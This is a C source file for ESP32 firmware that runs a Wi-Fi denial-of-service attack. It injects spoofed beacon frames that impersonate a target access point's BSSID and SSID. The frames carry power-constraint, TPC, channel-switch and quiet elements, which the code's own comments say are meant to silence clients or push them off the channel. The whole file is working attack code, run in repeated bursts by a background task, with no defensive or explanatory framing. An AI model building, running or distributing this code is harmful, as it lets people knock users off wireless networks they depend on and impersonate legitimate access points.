#include "beacon_spam.h"
#include "wifi_controller.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include <string.h>
#include <stdio.h>

#define BEACON_BURST_COUNT 20
#define BEACON_REST_TIME_MS 280

static TaskHandle_t     g_task_handle    = NULL;
static volatile bool    g_running        = false;
static uint8_t          g_target_bssid[6];
static uint8_t          g_target_channel;
static char             g_target_ssid[33];

/* Constructs and injects a spoofed beacon frame impersonating the target AP.
 *
 * The beacon carries three malicious Information Elements:
 *   32 — Power Constraint = 30: forces clients to compute TX power = 30 - 30 = 0 dBm
 *   35 — TPC Report: reinforces the power constraint
 *   37 — CSA (Channel Switch Announcement): orders clients to hop to a different
 *         channel immediately (Count=0)
 *   40 — Quiet Element: instructs clients to stop transmitting for 65535 TU
 *
 * These IEs target Spectrum Management-capable clients (802.11h).
 * The frame is injected on the STA interface via esp_wifi_80211_tx(). */
static esp_err_t send_beacon_frame(const uint8_t bssid[6], uint8_t channel,
                                   const char *ssid)
{
    if (!ssid || !bssid) return ESP_ERR_INVALID_ARG;

    uint8_t  packet[256];
    uint16_t offset = 0;

    /* ---- 802.11 MAC Header ---- */
    packet[offset++] = 0x80; /* Frame Control: Beacon */
    packet[offset++] = 0x00;
    packet[offset++] = 0x00; /* Duration */
    packet[offset++] = 0x00;
    memset(&packet[offset], 0xFF, 6); /* DA: Broadcast */
    offset += 6;
    memcpy(&packet[offset], bssid, 6); /* SA: spoofed AP BSSID */
    offset += 6;
    memcpy(&packet[offset], bssid, 6); /* BSSID: spoofed AP BSSID */
    offset += 6;
    packet[offset++] = 0x00; /* Sequence */
    packet[offset++] = 0x00;

    /* ---- Fixed Parameters ---- */
    memset(&packet[offset], 0x00, 8); /* Timestamp */
    offset += 8;
    packet[offset++] = 0x64; /* Beacon Interval: 100 TU */
    packet[offset++] = 0x00;
    packet[offset++] = 0x05; /* Capability: Spectrum Mgmt + Short Preamble */
    packet[offset++] = 0x01;

    /* ---- Tag 0: SSID ---- */
    uint8_t ssid_len = strlen(ssid);
    packet[offset++] = 0;
    packet[offset++] = ssid_len;
    memcpy(&packet[offset], ssid, ssid_len);
    offset += ssid_len;

    /* ---- Tag 1: Supported Rates ---- */
    packet[offset++] = 1;
    packet[offset++] = 4;
    packet[offset++] = 0x82;
    packet[offset++] = 0x84;
    packet[offset++] = 0x8B;
    packet[offset++] = 0x96;

    /* ---- Tag 3: DS Parameter (Channel) ---- */
    packet[offset++] = 3;
    packet[offset++] = 1;
    packet[offset++] = channel;

    /* ---- Tag 7: Country Info (required for TPC) ---- */
    packet[offset++] = 7;
    packet[offset++] = 6;
    packet[offset++] = 'U';
    packet[offset++] = 'S';
    packet[offset++] = ' ';
    packet[offset++] = 1;   /* First channel */
    packet[offset++] = 11;  /* Number of channels */
    packet[offset++] = 30;  /* Max TX power: 30 dBm */

    /* ---- Tag 32: Power Constraint ---- */
    /* Tells clients: local_max = 30, local_constraint = 30
     * Client TX power = 30 - 30 = 0 dBm → effectively silenced */
    packet[offset++] = 32;
    packet[offset++] = 1;
    packet[offset++] = 30;

    /* ---- Tag 35: TPC Report ---- */
    packet[offset++] = 35;
    packet[offset++] = 2;
    packet[offset++] = 30;  /* Link margin */
    packet[offset++] = 0;   /* TX power */

    /* ---- Tag 37: Channel Switch Announcement ---- */
    /* Orders immediate switch to a different channel */
    packet[offset++] = 37;
    packet[offset++] = 3;
    packet[offset++] = 1;   /* Mode: clients stop TX until switch */
    packet[offset++] = (channel == 13) ? 1 : 13; /* New channel */
    packet[offset++] = 0;   /* Count: switch immediately */

    /* ---- Tag 40: Quiet Element ---- */
    /* Radio silence for "radar measurements" */
    packet[offset++] = 40;
    packet[offset++] = 6;
    packet[offset++] = 1;   /* Quiet Count */
    packet[offset++] = 1;   /* Quiet Period: every beacon */
    packet[offset++] = 0xFF; /* Duration (low): max */
    packet[offset++] = 0xFF; /* Duration (high) */
    packet[offset++] = 0x00; /* Offset */
    packet[offset++] = 0x00;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, packet, offset, false);
    if (err == ESP_OK) {
        wifi_controller_frame_sent();
    } else {
        wifi_controller_frame_dropped();
    }
    return err;
}

static void beacon_spam_task(void *pvParameters)
{
    while (g_running) {
        for (int i = 0; i < BEACON_BURST_COUNT; i++) {
            send_beacon_frame(g_target_bssid, g_target_channel, g_target_ssid);
        }
        vTaskDelay(pdMS_TO_TICKS(BEACON_REST_TIME_MS));
    }

    wifi_controller_reset_counters();
    g_task_handle = NULL;
    vTaskDelete(NULL);
}

bool beacon_spam_start(const uint8_t bssid[6], uint8_t channel, const char *ssid)
{
    if (g_running) return false;
    if (!bssid || !ssid) return false;

    memcpy(g_target_bssid, bssid, 6);
    g_target_channel = channel;
    strncpy(g_target_ssid, ssid, 32);
    g_target_ssid[32] = '\0';

    wifi_controller_set_channel(channel);
    wifi_controller_reset_counters();

    g_running = true;
    BaseType_t ret = xTaskCreate(beacon_spam_task, "beacon_spam", 4096,
                                 NULL, 5, &g_task_handle);
    if (ret != pdPASS) {
        g_running = false;
        g_task_handle = NULL;
        return false;
    }
    return true;
}

void beacon_spam_stop(void)
{
    g_running = false;
    /* Wait briefly for the task to exit cleanly */
    for (int i = 0; i < 50 && g_task_handle != NULL; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
}

bool beacon_spam_is_running(void)
{
    return g_running;
}

void beacon_spam_get_target(char *ssid_out, uint8_t *bssid_out,
                            uint8_t *channel_out)
{
    if (ssid_out) strcpy(ssid_out, g_target_ssid);
    if (bssid_out) memcpy(bssid_out, g_target_bssid, 6);
    if (channel_out) *channel_out = g_target_channel;
}
